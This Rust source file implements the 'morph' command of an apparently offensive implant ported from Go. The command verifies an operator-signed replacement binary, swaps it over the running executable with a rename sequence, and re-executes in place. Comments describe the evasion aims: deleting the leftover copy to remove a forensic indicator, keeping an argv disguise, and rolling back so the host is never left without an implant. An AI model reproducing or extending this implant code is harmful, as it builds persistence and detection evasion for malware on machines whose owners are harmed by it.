//! `morph`: replace this implant's own binary with an operator-signed variant
//! and re-execute in place (Module I).
//!
//! The contract is `core-rs/testdata/morph-vectors.json`, a byte-identical copy
//! of `pkg/morph/testdata/morph-vectors.json`; a Go test compares the two.
//!
//! # Why this one is different from every other command
//!
//! The others answer a question. This one EXECUTES BYTES. A port whose signature
//! check is subtly weaker does not return a wrong string — it runs code the
//! operator did not send. So the order is part of the contract and is written
//! out here rather than left to the reader:
//!
//! 1. an EMPTY payload is refused, before anything else, so a zero-byte file
//!    cannot produce a verdict about nothing;
//! 2. the SIGNATURE, over the raw file bytes;
//! 3. and only then the executable SHAPE.
//!
//! A payload that fails both 2 and 3 is refused with 2's answer. A port that
//! looked at the file's shape first would report on bytes nobody authenticated.
//!
//! # The shape check is not a formality
//!
//! It is what keeps a valid signature from being permission to exec anything: a
//! signed shell script is still refused. Only the first four bytes are read, so
//! it is a plausibility filter and not a validator — a truncated ELF passes it
//! and fails at exec.
//!
//! # Divergence: one key, not several
//!
//! Go tries EVERY baked operator key and accepts any match. This core holds the
//! single key its build was stamped with, so a variant signed by a second
//! operator is accepted there and refused here. Stricter, and recorded.

use sha2::{Digest as _, Sha256};

use crate::command_verify::OperatorKey;

/// Why a candidate binary was refused. The strings are Go's, because an operator
/// reads them.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum MorphError {
    Empty,
    BadSignature,
    NotExecutable,
}

impl MorphError {
    pub fn text(self) -> &'static str {
        match self {
            MorphError::Empty => "empty binary payload",
            MorphError::BadSignature => "binary signature verification failed",
            MorphError::NotExecutable => "payload does not look like a native executable",
        }
    }
}

impl std::fmt::Display for MorphError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(self.text())
    }
}

/// The hex SHA-256 of a payload, for operator-facing confirmation. Never the
/// binary itself.
pub fn digest(b: &[u8]) -> String {
    let mut h = Sha256::new();
    h.update(b);
    hex::encode(h.finalize())
}

/// Does `b` begin with a native-executable magic?
///
/// Five families, and the exact bytes matter: Mach-O appears in four spellings
/// because of endianness and word size, and a port that handled one of each
/// pair would refuse half the mac builds. ONLY FOUR BYTES ARE READ.
pub fn looks_executable(b: &[u8]) -> bool {
    if b.len() < 4 {
        return false;
    }
    match (b[0], b[1], b[2], b[3]) {
        (0x7f, b'E', b'L', b'F') => true,
        // PE: only the two-byte DOS signature is checked, so a DOS stub counts.
        (b'M', b'Z', _, _) => true,
        (0xFE, 0xED, 0xFA, 0xCE | 0xCF) => true,
        (0xCE | 0xCF, 0xFA, 0xED, 0xFE) => true,
        (0xCA, 0xFE, 0xBA, 0xBE) => true,
        _ => false,
    }
}

/// Validate a candidate replacement binary. No filesystem side effects.
///
/// The order is the contract; see the module docs.
pub fn prepare(key: &OperatorKey, binary: &[u8], signature_b64: &str) -> Result<(), MorphError> {
    if binary.is_empty() {
        return Err(MorphError::Empty);
    }
    if !key.verify_bytes(binary, signature_b64) {
        return Err(MorphError::BadSignature);
    }
    if !looks_executable(binary) {
        return Err(MorphError::NotExecutable);
    }
    Ok(())
}

/// The operator-facing answer to `morph verify`.
pub fn verified_line(path: &str, size: usize, digest: &str) -> String {
    format!(
        "verified: {path} ({size} bytes, sha256 {digest}) — signature OK, executable OK; ready to morph"
    )
}

/// The out-of-band note emitted immediately before the re-exec.
///
/// This core has no progress sink wired into the dispatch, so the note goes
/// nowhere — which is also what a Go rascal does when its context carries no
/// progress callback. The operator sees the implant reconnect instead.
pub fn swap_notice(size: usize, digest: &str) -> String {
    format!("morph: swapping to {size}-byte variant (sha256 {digest}), re-executing in place now")
}

/// Replace the file at `exe_path` with `new_binary`, using the rename dance so
/// it works while the file is executing.
///
/// THE ORDER IS WHAT MAKES IT WORK, and it is not interchangeable:
///
/// 1. stage the bytes at a sibling `.<base>.new` — the same directory means the
///    same filesystem, so the rename below cannot fail across devices;
/// 2. rename the live executable to `<exe>.old`, which unlinks the directory
///    entry while the running text stays mapped by inode;
/// 3. rename the staged file into place;
/// 4. best-effort remove `<exe>.old`, and set mode 0755.
///
/// If step 3 fails it ROLLS BACK, because a host left with no implant is worse
/// than a host still running the old one.
///
/// Factored out of [`replace_self_and_exec`] so the filesystem logic can be
/// tested without replacing the test binary.
pub fn install_variant(exe_path: &std::path::Path, new_binary: &[u8]) -> Result<(), String> {
    use std::fs;

    let dir = exe_path
        .parent()
        .ok_or("resolve self: no parent directory")?;
    let base = exe_path
        .file_name()
        .ok_or("resolve self: no file name")?
        .to_string_lossy()
        .into_owned();
    let tmp = dir.join(format!(".{base}.new"));
    let old = {
        let mut p = exe_path.as_os_str().to_owned();
        p.push(".old");
        std::path::PathBuf::from(p)
    };

    fs::write(&tmp, new_binary).map_err(|e| format!("stage new image: {e}"))?;
    // THE MODE IS SET ON THE STAGED FILE, before it is in place — and exactly
    // once.
    //
    // The reference chmods AFTER the rename, because Go's os.WriteFile applies
    // the mode through the process umask: under umask 077 its 0755 becomes
    // 0700, so the chmod is what actually guarantees an executable image. Rust's
    // set_permissions is a chmod and is NOT masked, so one call does it — and
    // doing it here closes a window the reference leaves open, where the new
    // image is already the executable and not yet executable. MEASURED: a
    // second call after the rename changes nothing, which is how this was
    // found — the mutation that deleted it broke no test.
    set_executable(&tmp);

    let _ = fs::remove_file(&old);
    if let Err(e) = fs::rename(exe_path, &old) {
        let _ = fs::remove_file(&tmp);
        return Err(format!("move current aside: {e}"));
    }
    if let Err(e) = fs::rename(&tmp, exe_path) {
        // Roll back: the old image goes back where it was.
        let _ = fs::rename(&old, exe_path);
        let _ = fs::remove_file(&tmp);
        return Err(format!("install new image: {e}"));
    }
    // The aside copy goes: `<exe>.old` is a second copy of the image the
    // operator is shedding, which is the indicator a morph exists to remove.
    let _ = fs::remove_file(&old);
    Ok(())
}

#[cfg(unix)]
fn set_executable(p: &std::path::Path) {
    use std::os::unix::fs::PermissionsExt;
    let _ = std::fs::set_permissions(p, std::fs::Permissions::from_mode(0o755));
}

#[cfg(not(unix))]
fn set_executable(_p: &std::path::Path) {}

/// Install `new_binary` over this executable and re-execute it in place.
///
/// On success this never returns: the process image is replaced and the PID
/// stays the same. The ORIGINAL argv and environment are preserved, so an argv
/// disguise and the operator's flags survive the morph.
///
/// Unix only, as in the reference: Windows has no exec that replaces the image,
/// and a spawn-then-exit handoff is a different thing with different
/// observability. The reference refuses there and so does this.
#[cfg(unix)]
pub fn replace_self_and_exec(new_binary: &[u8]) -> Result<(), String> {
    use std::os::unix::process::CommandExt;

    let exe = std::env::current_exe().map_err(|e| format!("resolve self: {e}"))?;
    // The symlink is resolved BEFORE the swap: writing through a symlink would
    // replace the link's target under a name the operator did not name, and on
    // some hosts /proc/self/exe is exactly such a link.
    let exe = std::fs::canonicalize(&exe).unwrap_or(exe);

    install_variant(&exe, new_binary)?;

    let args: Vec<String> = std::env::args().skip(1).collect();
    // exec() only returns on failure.
    let e = std::process::Command::new(&exe).args(&args).exec();
    Err(format!("re-exec: {e}"))
}

#[cfg(not(unix))]
pub fn replace_self_and_exec(_new_binary: &[u8]) -> Result<(), String> {
    Err("runtime morphing not supported on this platform (needs unix syscall.Exec)".into())
}

/// `morph [verify] <path> <signature-b64>`.
///
/// Returns the operator-facing text. On a successful non-dry-run this does not
/// return at all.
pub fn morph(key: &OperatorKey, args: &str) -> Result<String, String> {
    let mut parts: Vec<&str> = args.split_whitespace().collect();
    let dry_run = parts.first() == Some(&"verify");
    if dry_run {
        parts.remove(0);
    }
    if parts.len() < 2 {
        return Err("usage: morph [verify] <path> <signature-b64>".into());
    }
    let (path, sig) = (parts[0], parts[1]);

    let data = std::fs::read(path).map_err(|e| format!("read variant: {e}"))?;
    prepare(key, &data, sig).map_err(|e| format!("morph rejected: {e}"))?;

    let d = digest(&data);
    if dry_run {
        return Ok(verified_line(path, data.len(), &d));
    }

    // The note goes nowhere without a progress sink, exactly as in the
    // reference; it is produced so the string exists in one place and is
    // checked against Go's.
    let _ = swap_notice(data.len(), &d);

    replace_self_and_exec(&data).map_err(|e| format!("morph failed: {e}"))?;
    Ok("morphed".into()) // unreachable on unix success
}
